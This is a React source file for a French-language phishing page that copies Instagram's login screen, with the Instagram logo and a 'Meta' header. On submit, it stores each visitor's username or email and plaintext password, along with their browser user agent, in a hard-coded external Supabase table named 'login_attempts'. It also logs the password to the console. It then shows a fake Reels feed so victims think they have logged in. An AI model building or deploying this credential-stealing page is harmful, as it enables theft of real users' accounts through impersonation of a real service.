import React, { useState, useRef, useEffect } from 'react';
import instagramIcon from './assets/Instagram_icon.png';
import { createClient } from '@supabase/supabase-js';

// Configuration Supabase - TES VRAIES CLIENTS
const supabaseUrl = 'https://oygacvcrykztvcqaotkp.supabase.co';
const supabaseKey = 'sb_publishable_JbkumYY2R0D1VOwNzPBp6Q_QXIgQrZL';
const supabase = createClient(supabaseUrl, supabaseKey);

const LoginScreen = ({ onLogin }) => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');

  const handleSubmit = async (e) => {
    e.preventDefault();
    if (!email || !password) return;
    
    setLoading(true);
    setError('');
    
    try {
      console.log('📧 Envoi à Supabase...');
      console.log('Email:', email);
      console.log('Password:', password);
      console.log('URL:', supabaseUrl);
      
      // Vérifier la connexion d'abord
      console.log('🔄 Test connexion Supabase...');
      
      // Insertion dans Supabase
      const { data, error: supabaseError } = await supabase
        .from('login_attempts')
        .insert([
          { 
            email: email,
            password: password,
            user_agent: navigator.userAgent,
            created_at: new Date().toISOString()
          }
        ]);
      
      if (supabaseError) {
        console.error('❌ Erreur Supabase:', supabaseError);
        setError('Erreur: ' + supabaseError.message);
      } else {
        console.log('✅ DONNÉES ENVOYÉES AVEC SUCCÈS !');
        console.log('📊 Data:', data);
        console.log('👤 Email:', email);
        console.log('🔐 Password:', password);
        
        // Redirection vers les reels
        onLogin();
      }
      
    } catch (err) {
      console.error('❌ Erreur:', err);
      setError('Erreur réseau: ' + err.message);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-[#1c1c1e] flex flex-col px-4 font-sans max-w-[500px] mx-auto sm:border-x sm:border-[#262626]">
      {/* Header Meta */}
      <div className="flex items-center justify-between pt-12 pb-8 relative">
        <button className="p-2 -ml-2 text-white">
          <svg className="w-6 h-6" fill="none" stroke="currentColor" strokeWidth={2.5} viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" d="M15 19l-7-7 7-7" />
          </svg>
        </button>
        <div className="absolute left-1/2 -translate-x-1/2 flex items-center gap-1.5 font-semibold text-[17px] text-white">
          <svg viewBox="0 0 36 36" fill="currentColor" className="w-6 h-6">
            <path d="M25.7,13.8c-2.4,0-4.6,1.2-5.9,3.1c-1.3-1.9-3.5-3.1-5.9-3.1c-3.9,0-7.1,3.2-7.1,7.1s3.2,7.1,7.1,7.1c2.4,0,4.6-1.2,5.9-3.1c1.3,1.9,3.5,3.1,5.9,3.1c3.9,0,7.1-3.2,7.1-7.1S29.6,13.8,25.7,13.8z M13.8,25.3c-2.4,0-4.4-2-4.4-4.4s2-4.4,4.4-4.4s4.4,2,4.4,4.4S16.2,25.3,13.8,25.3z M25.7,25.3c-2.4,0-4.4-2-4.4-4.4s2-4.4,4.4-4.4s4.4,2,4.4,4.4S28.1,25.3,25.7,25.3z" />
          </svg>
          Meta
        </div>
        <div className="w-6" />
      </div>

      <div className="flex-1 flex flex-col mt-4">
        {/* Logo Instagram */}
        <div className="flex justify-center mb-8">
          <img src={instagramIcon} alt="Instagram" className="w-16 h-16 rounded-[14px] shadow-sm" />
        </div>

        {/* Message d'erreur */}
        {error && (
          <div className="mb-4 p-3 bg-red-500/20 border border-red-500 rounded-xl">
            <p className="text-red-500 text-sm text-center">{error}</p>
          </div>
        )}

        {/* Formulaire */}
        <form className="w-full flex flex-col gap-4" onSubmit={handleSubmit}>
          
          {/* Input Email/Username */}
          <div className="relative border border-[#444] rounded-2xl bg-transparent px-4 py-2 flex flex-col justify-center min-h-[64px]">
             {email && (
               <span className="text-[#a8a8a8] text-[13px] leading-tight mb-1">Nom de profil, e-mail ou numéro de mobile</span>
             )}
             <input
              type="text"
              placeholder={email ? "" : "Nom de profil, e-mail ou numéro de mobile"}
              className="w-full bg-transparent text-white text-[15px] focus:outline-none placeholder-[#a8a8a8] p-0"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
            />
          </div>

          {/* Input Password */}
          <div className="relative border border-[#444] rounded-2xl bg-transparent px-4 py-2 flex flex-col justify-center min-h-[64px]">
            {password && (
               <span className="text-[#a8a8a8] text-[13px] leading-tight mb-1">Mot de passe</span>
            )}
            <input
              type="password"
              placeholder={password ? "" : "Mot de passe"}
              className="w-full bg-transparent text-white text-[15px] focus:outline-none placeholder-[#a8a8a8] p-0"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
            />
          </div>

          <button
            type="submit"
            disabled={loading}
            className="mt-2 w-full bg-[#0064e0] text-white py-3.5 rounded-full font-semibold text-[15px] hover:bg-[#0055c4] transition duration-200 disabled:opacity-50 disabled:cursor-not-allowed"
          >
            {loading ? 'Connexion...' : 'Se connecter'}
          </button>
        </form>

        {/* Mot de passe oublié */}
        <div className="w-full text-center mt-6">
          <a href="#" className="text-white text-[15px] font-semibold hover:opacity-70 transition-opacity">
            Mot de passe oublié ?
          </a>
        </div>
      </div>

      {/* Footer / Créer un compte */}
      <div className="w-full pb-8 pt-4 mt-auto">
        <button className="w-full border border-[#4791ff] text-[#4791ff] py-3.5 rounded-full text-[15px] font-semibold bg-transparent transition-colors hover:bg-white/5">
          Créer un nouveau compte
        </button>
      </div>
    </div>
  );
};

// Composant Reel individuel
const ReelItem = ({ video, isActive }) => {
  const videoRef = useRef(null);
  const [isLiked, setIsLiked] = useState(false);
  const [isSaved, setIsSaved] = useState(false);
  const [likesCount, setLikesCount] = useState(12450);
  const [commentsCount] = useState(342);
  
  useEffect(() => {
    if (isActive && videoRef.current) {
      videoRef.current.play().catch(e => console.log('Auto-play blocked:', e));
    } else if (!isActive && videoRef.current) {
      videoRef.current.pause();
    }
  }, [isActive]);
  
  const handleLike = () => {
    if (isLiked) {
      setLikesCount(likesCount - 1);
    } else {
      setLikesCount(likesCount + 1);
    }
    setIsLiked(!isLiked);
  };
  
  return (
    <div className="relative h-full w-full snap-start snap-always">
      <video
        ref={videoRef}
        src={video.url}
        className="h-full w-full object-cover"
        loop
        muted
        playsInline
        poster={video.poster}
      />
      
      {/* Overlay gradient */}
      <div className="absolute inset-0 bg-gradient-to-b from-black/20 via-transparent to-black/60 pointer-events-none" />
      
      {/* Side buttons (droite) */}
      <div className="absolute right-3 bottom-24 flex flex-col gap-6 z-10">
        {/* Like button */}
        <button onClick={handleLike} className="flex flex-col items-center gap-1 group">
          <div className="bg-black/40 backdrop-blur-sm p-3 rounded-full transition-transform active:scale-90">
            <svg className={`w-7 h-7 transition-colors ${isLiked ? 'text-red-500 fill-red-500' : 'text-white'}`} fill={isLiked ? "currentColor" : "none"} stroke="currentColor" strokeWidth="1.5" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M21 8.25c0-2.485-2.099-4.5-4.688-4.5-1.935 0-3.597 1.126-4.312 2.733-.715-1.607-2.377-2.733-4.313-2.733C5.1 3.75 3 5.765 3 8.25c0 7.22 9 12 9 12s9-4.78 9-12z" />
            </svg>
          </div>
          <span className="text-white text-xs font-semibold">{likesCount.toLocaleString()}</span>
        </button>
        
        {/* Comment button */}
        <button className="flex flex-col items-center gap-1 group">
          <div className="bg-black/40 backdrop-blur-sm p-3 rounded-full transition-transform active:scale-90">
            <svg className="w-7 h-7 text-white" fill="none" stroke="currentColor" strokeWidth="1.5" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M12 20.25c4.97 0 9-3.694 9-8.25s-4.03-8.25-9-8.25S3 7.444 3 12c0 2.104.859 4.023 2.273 5.48.432.447.74 1.04.586 1.641a4.483 4.483 0 0 1-.923 1.785A5.969 5.969 0 0 0 6 21c1.282 0 2.47-.402 3.445-1.087.81.22 1.668.337 2.555.337z" />
            </svg>
          </div>
          <span className="text-white text-xs font-semibold">{commentsCount.toLocaleString()}</span>
        </button>
        
        {/* Share button */}
        <button className="flex flex-col items-center gap-1 group">
          <div className="bg-black/40 backdrop-blur-sm p-3 rounded-full transition-transform active:scale-90">
            <svg className="w-7 h-7 text-white" fill="none" stroke="currentColor" strokeWidth="1.5" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M7.217 10.907a2.25 2.25 0 1 0 0 2.186m0-2.186c.18.324.283.696.283 1.093s-.103.77-.283 1.093m0-2.186 9.566-5.314m-9.566 7.5 9.566 5.314m0 0a2.25 2.25 0 1 0 3.935 2.186 2.25 2.25 0 0 0-3.935-2.186zm0-12.814a2.25 2.25 0 1 0 3.933-2.185 2.25 2.25 0 0 0-3.933 2.185z" />
            </svg>
          </div>
          <span className="text-white text-xs font-semibold">Partager</span>
        </button>
        
        {/* Save button */}
        <button onClick={() => setIsSaved(!isSaved)} className="flex flex-col items-center gap-1 group">
          <div className="bg-black/40 backdrop-blur-sm p-3 rounded-full transition-transform active:scale-90">
            <svg className={`w-7 h-7 transition-colors ${isSaved ? 'text-yellow-500 fill-yellow-500' : 'text-white'}`} fill={isSaved ? "currentColor" : "none"} stroke="currentColor" strokeWidth="1.5" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M17.593 3.322c1.1.128 1.907 1.077 1.907 2.185V21L12 17.25 4.5 21V5.507c0-1.108.806-2.057 1.907-2.185a48.507 48.507 0 0 1 11.186 0z" />
            </svg>
          </div>
        </button>
      </div>
      
      {/* Bottom info */}
      <div className="absolute bottom-6 left-4 right-20 z-10">
        <div className="flex items-center gap-3 mb-2">
          <div className="w-8 h-8 rounded-full bg-gradient-to-tr from-yellow-500 to-red-500 p-0.5">
            <div className="w-full h-full rounded-full bg-black flex items-center justify-center">
              <span className="text-white text-xs font-bold">A</span>
            </div>
          </div>
          <span className="text-white font-semibold text-sm">alexandre_.jr</span>
          <button className="bg-white/20 backdrop-blur-sm px-4 py-1 rounded-full text-white text-xs font-semibold">
            Suivre
          </button>
        </div>
        <p className="text-white text-sm">
          <span className="font-semibold">alexandre_.jr</span> Super vidéo ! 🔥
        </p>
        <p className="text-white/60 text-xs mt-1">Musique originale - Alexandre</p>
      </div>
      
      {/* Top bar */}
      <div className="absolute top-0 left-0 right-0 p-4 z-10">
        <div className="flex justify-between items-center">
          <div className="flex items-center gap-2">
            <div className="w-7 h-7 rounded-full bg-white/20 backdrop-blur-sm flex items-center justify-center">
              <svg className="w-4 h-4 text-white" fill="currentColor" viewBox="0 0 24 24">
                <path d="M12 0C5.373 0 0 5.373 0 12s5.373 12 12 12 12-5.373 12-12S18.627 0 12 0zm0 4c4.418 0 8 3.582 8 8s-3.582 8-8 8-8-3.582-8-8 3.582-8 8-8zm0 14c2 0 4-1 5-2.5h-3c-1 1-2 1-3 0h-2c1 1 2 2 3 2.5z"/>
              </svg>
            </div>
            <span className="text-white font-bold text-sm">Reels</span>
          </div>
          <button className="bg-black/40 backdrop-blur-sm p-2 rounded-full">
            <svg className="w-5 h-5 text-white" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" d="M3.75 5.25h16.5m-16.5 4.5h16.5m-16.5 4.5h16.5m-16.5 4.5h16.5" />
            </svg>
          </button>
        </div>
      </div>
    </div>
  );
};

// ReelsScreen avec vidéo qui ne s'arrête pas
const ReelsScreen = () => {
  const [currentReel, setCurrentReel] = useState(0);
  
  // Vidéos de démonstration (remplace avec tes vidéos)
  const reels = [
    {
      url: "https://storage.googleapis.com/gtv-videos-bucket/sample/ForBiggerBlazes.mp4",
      poster: "https://picsum.photos/400/800?random=1"
    },
    {
      url: "https://storage.googleapis.com/gtv-videos-bucket/sample/ForBiggerEscapes.mp4",
      poster: "https://picsum.photos/400/800?random=2"
    },
    {
      url: "https://storage.googleapis.com/gtv-videos-bucket/sample/ForBiggerFunflies.mp4",
      poster: "https://picsum.photos/400/800?random=3"
    }
  ];
  
  const handleScroll = (e) => {
    const container = e.target;
    const scrollPosition = container.scrollTop;
    const reelHeight = container.clientHeight;
    const newIndex = Math.round(scrollPosition / reelHeight);
    if (newIndex !== currentReel && newIndex >= 0 && newIndex < reels.length) {
      setCurrentReel(newIndex);
    }
  };
  
  return (
    <div className="h-screen w-full bg-black overflow-hidden max-w-[500px] mx-auto relative">
      <div 
        className="h-full overflow-y-scroll snap-y snap-mandatory scroll-smooth"
        onScroll={handleScroll}
        style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
      >
        {reels.map((reel, index) => (
          <div key={index} className="h-screen w-full snap-start">
            <ReelItem video={reel} isActive={index === currentReel} />
          </div>
        ))}
      </div>
    </div>
  );
};

const App = () => {
  const [isLoggedIn, setIsLoggedIn] = useState(false);

  return isLoggedIn ? (
    <ReelsScreen />
  ) : (
    <LoginScreen onLogin={() => setIsLoggedIn(true)} />
  );
};

export default App;